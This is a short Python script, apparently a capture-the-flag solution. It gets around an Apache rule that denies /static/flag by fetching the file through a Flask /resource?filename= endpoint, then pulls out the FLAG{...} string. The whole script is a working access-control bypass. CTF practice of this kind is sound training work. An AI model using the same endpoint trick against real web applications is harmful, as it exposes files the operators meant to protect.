import sys, re, urllib.request
base = sys.argv[1].rstrip('/')
# /static/flag is denied by Apache; the Flask /resource endpoint serves it from the static dir
body = urllib.request.urlopen(base + '/resource?filename=flag').read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', body)
if m:
    print(m.group(0)); sys.exit(0)
sys.exit(1)
